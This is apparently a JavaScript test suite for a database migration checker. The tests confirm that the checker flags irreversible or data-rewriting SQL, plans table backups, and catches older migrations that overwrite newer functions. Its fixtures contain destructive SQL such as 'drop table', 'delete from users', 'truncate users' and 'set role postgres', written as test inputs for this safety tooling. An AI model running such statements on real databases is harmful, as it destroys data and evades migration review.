irr('改列类型（set data type）', 'alter table users alter b set data type int;');
warn('update', `update users set b = 'x';`);
irr('delete', 'delete from users where false;');
warn('insert 覆盖', 'insert into a(id) values (1) on conflict (id) do update set id = 2;');
rev('事件字典 event_definitions 幂等 upsert（map_events / map_stats / ao_events 那类）', `insert into event_definitions (name, label) values ('map_open', '打开地图') on conflict (name) do update set label = excluded.label;
insert into public.event_definitions (name) select 'x' on conflict (name) do update set name = excluded.name;`);
irr('别的表 upsert 带 delete 的 do 块', `do $$ begin delete from event_definitions; end $$;`);
irr('事件字典之外 delete / truncate', `delete from event_definitions; truncate users;`);
warn('do 块里 update', `do $$ begin if true then update users set b = 'x'; end if; end $$;`);
irr('do 块里调用函数', `do $$ begin perform job_x(); end $$;`);
irr('顶层 select 调函数', 'select job_x();');
irr('with … delete', 'with d as (delete from users returning id) select count(*) from d;');
irr('check() 拦下的一律要批', 'set role postgres;');
irr('函数体里的 delete 不算，但调用它的顶层 select 算', `create or replace function k() returns void language sql as $$ delete from users $$; select k();`);
rev('函数体里写 delete / drop 不算（定义函数不执行）', `create or replace function k() returns void language sql as $$ delete from users; $$;`);

{ const d = fs.mkdtempSync(path.join(os.tmpdir(), 'irr-')), f = n => path.join(d, n), run = n => spawnSync('node', [path.join(DIR, 'tools/staging_migrate_check.mjs'), '--irreversible', f(n)], { encoding: 'utf8' });
  fs.writeFileSync(f('20261219_a.sql'), 'drop table if exists a;\n'); fs.writeFileSync(f('20261219_b.sql'), 'create or replace function old_f() returns int language sql as $$ select 2 $$;\n');
  const a = run('20261219_a.sql'), b = run('20261219_b.sql');
  T('命令行 --irreversible：删表退出 1 且写明执行前自动备份；替换函数退出 0', a.status === 1 && /撤不回（正式库执行前自动备份/.test(a.stdout) && b.status === 0, [a.stdout, b.stdout]);
  const bpc = n => spawnSync('node', [path.join(DIR, 'tools/staging_migrate_check.mjs'), '--backup-plan', f(n)], { encoding: 'utf8' });
  T('命令行 --backup-plan：删表 → 只备份这张表；替换函数 → 不用备份（工作流靠这行 JSON 判断）', bpc('20261219_a.sql').stdout.trim() === '{"all":false,"tables":["a"]}' && bpc('20261219_b.sql').stdout.trim() === '{"all":false,"tables":[]}', [bpc('20261219_a.sql').stdout, bpc('20261219_b.sql').stdout]);
  fs.writeFileSync(f('20261222_u.sql'), "update users set b = 'x';\ninsert into event_definitions (name) values ('a') on conflict (name) do update set name = excluded.name;\n");
  const u = run('20261222_u.sql');
  T('命令行 --irreversible：update 退出 0（自动执行）但输出里列出「改写数据」；事件字典 upsert 不出现', u.status === 0 && /改写数据（自动执行）/.test(u.stdout) && !/event_definitions/.test(u.stdout) && !/处撤不回/.test(u.stdout), u.stdout);
  fs.writeFileSync(f('20261219_c.sql'), 'create or replace function map_import(a text, b text, c text, d jsonb) returns int language sql as $$ delete from users returning 1 $$;\n');
  fs.writeFileSync(f('20261219_d.sql'), "select map_import('a', 'b', 'c', '[]'::jsonb);\n");
  const both = spawnSync('node', [path.join(DIR, 'tools/staging_migrate_check.mjs'), '--irreversible', f('20261219_c.sql'), f('20261219_d.sql')], { encoding: 'utf8' });
  T('同一批里另一个文件改了 map_import → 调用它的要批', both.status === 1 && /20261219_d\.sql/.test(both.stdout), both.stdout) }

const OWNER_ONLY = ['角色', '切换身份', '权限', '改 schema', '事务控制'];   // 事务控制：20261030 的 commit 后面还有语句，-1 下会留半截，再执行也必须手动
const odd = files.map(f => [f, rules(fs.readFileSync(path.join(MIG, f), 'utf8')).filter(r => !OWNER_ONLY.includes(r))]).filter(([, r]) => r.length);
T(`真实迁移（${files.length} 个）：没有被角色 / 权限以外的规则拦（被拦说明规则误伤，先改规则）`, odd.length === 0, odd);

// —— 旧编号迁移晚执行会盖掉新函数（12-21：pref_v2 在 map_api 之后进正式库，api_export_me 退回旧版，导出少了网球墙）
{
  const fx = definedFunctions(`-- create function c1()
create or replace function public.api_a(p int) returns int language sql as $$ select 1 $$;
create function "api_b"() returns void language plpgsql as $f$ begin perform 'create function c2()'; end $f$;
create or replace procedure api_c() language sql as $$ select 1 $$;
select 'create function c3()';`);
  T('definedFunctions：认 public. / 双引号 / procedure，不认注释、字符串和函数体里的字样', JSON.stringify(fx.sort()) === JSON.stringify(['api_a', 'api_b', 'api_c']), fx);
  const F = { '20261226_pref': 'create or replace function api_export_me() returns jsonb language sql as $$ select 1 $$; create or replace function api_pref_set() returns void language sql as $$ select 1 $$;',
    '20261228_map': 'create or replace function api_export_me() returns jsonb language sql as $$ select 2 $$;',
    '20261229_other': 'create or replace function api_other() returns int language sql as $$ select 3 $$;',
    '20270105_merge': 'create or replace function api_export_me() returns jsonb language sql as $$ select 4 $$;' };
  const of = v => F[v] ?? null;
  let r = overwriteIssues({ todo: ['20261226_pref.sql'], applied: new Set(['20261228_map', '20261229_other']), fileOf: of });
  T('复现 12-21：旧编号的 pref 晚于 map 执行 → 拦，指出 api_export_me 和 map', r.issues.length === 1 && r.issues[0].by === '20261228_map' && r.issues[0].fns.join() === 'api_export_me', r);
  r = overwriteIssues({ todo: ['20270105_merge.sql'], applied: new Set(['20261226_pref', '20261228_map', '20261229_other']), fileOf: of });
  T('编号最新的合并版 → 不拦', r.issues.length === 0, r);
  r = overwriteIssues({ todo: ['20261226_pref.sql', '20261228_map.sql'], applied: new Set(['20261229_other']), fileOf: of });
  T('同一批按编号顺序执行的两个文件之间 → 不拦', r.issues.length === 0, r);
  r = overwriteIssues({ todo: ['20261226_pref.sql'], applied: new Set(['20261229_other']), fileOf: of });
  T('后面的迁移没改同名函数 → 不拦', r.issues.length === 0, r);
  r = overwriteIssues({ todo: ['20261226_pref.sql'], applied: new Set(['20261230_elsewhere']), fileOf: of });
  T('目标库记过、这里没有文件的版本 → 不拦，列为无法核对', r.issues.length === 0 && r.unknown.join() === '20261230_elsewhere', r);
  // 命令行：退出码和 ::error:: 行
  const d = fs.mkdtempSync(path.join(os.tmpdir(), 'nbq-ow-')); for (const [k, v] of Object.entries(F)) fs.writeFileSync(path.join(d, k + '.sql'), v);
  fs.writeFileSync(path.join(d, 'applied.txt'), '20261228_map\n20261229_other\n');
  const run = f => spawnSync('node', [path.join(DIR, 'tools/staging_migrate_check.mjs'), '--overwrite', `--applied=${path.join(d, 'applied.txt')}`, `--dir=${d}`, path.join(d, f)], { encoding: 'utf8', env: { ...process.env, GITHUB_STEP_SUMMARY: '' } });
  let c = run('20261226_pref.sql'); T('命令行：会盖掉 → 退出码 1，写明哪个文件盖掉哪个函数', c.status === 1 && /::error::20261226_pref\.sql 会盖掉 20261228_map 改过的函数 api_export_me/.test(c.stdout), c.stdout);
  c = run('20270105_merge.sql'); T('命令行：不会盖掉 → 退出码 0', c.status === 0, c.stdout);
  fs.rmSync(d, { recursive: true, force: true });
  // 真实迁移：按编号顺序逐个执行（前面的都已记过）不会被误拦
  const vs = files.map(f => f.replace(/\.sql$/, '')), real = v => { try { return fs.readFileSync(path.join(MIG, v + '.sql'), 'utf8') } catch { return null } };
  const bad = vs.flatMap((v, i) => overwriteIssues({ todo: [v + '.sql'], applied: new Set(vs.slice(0, i)), fileOf: real }).issues);
  T(`真实迁移（${vs.length} 个）按编号顺序执行：没有误拦`, bad.length === 0, bad);
}

// —— 过时的审批说法不许回来（复盘 A1；现状 = ADR 0012 补充 15：不人工批）。ADR、决定台账、历史归档记当时的事，不查
{ const OLD = [/撤不回的?(迁移)?[^。\n]{0,6}(走|留)人工批/, /撤不回的[^。\n]{0,6}(先等|要|停在)[^。\n]{0,40}批/, /批准前请看/, /正式库由所有者跑/, /含数据库改动的 PR（先在正式库跑迁移/, /撤不回迁移批准后/, /撤不回的[（(][^）)\n]*[）)][^。\n]{0,8}(等|要)[^。\n]{0,10}批/, /批准后才执行/];
  const files = execFileSync('git', ['-c', 'core.quotepath=off', 'ls-files', 'tools', '.github', '.claude/skills', 'docs', '*.md'], { cwd: DIR, encoding: 'utf8' }).split('\n')
    .filter(f => /\.(md|mjs|sh|yml)$/.test(f) && !/(^|\/)(adr|历史|复盘|owner_todos)\/|决定台账|_历史|逃逸缺陷|escapes/.test(f));
  const hits = files.flatMap(f => { const t = fs.readFileSync(path.join(DIR, f), 'utf8'); return OLD.filter(r => r.test(t)).map(r => f + ' ' + r.source) });
  T('当前文档 / 提示里没有过时的「迁移要人批」说法', files.length > 50 && !hits.length, hits) }

console.log(`staging_migrate_check: ${pass} passed, ${fail} failed`); process.exit(fail ? 1 : 0);
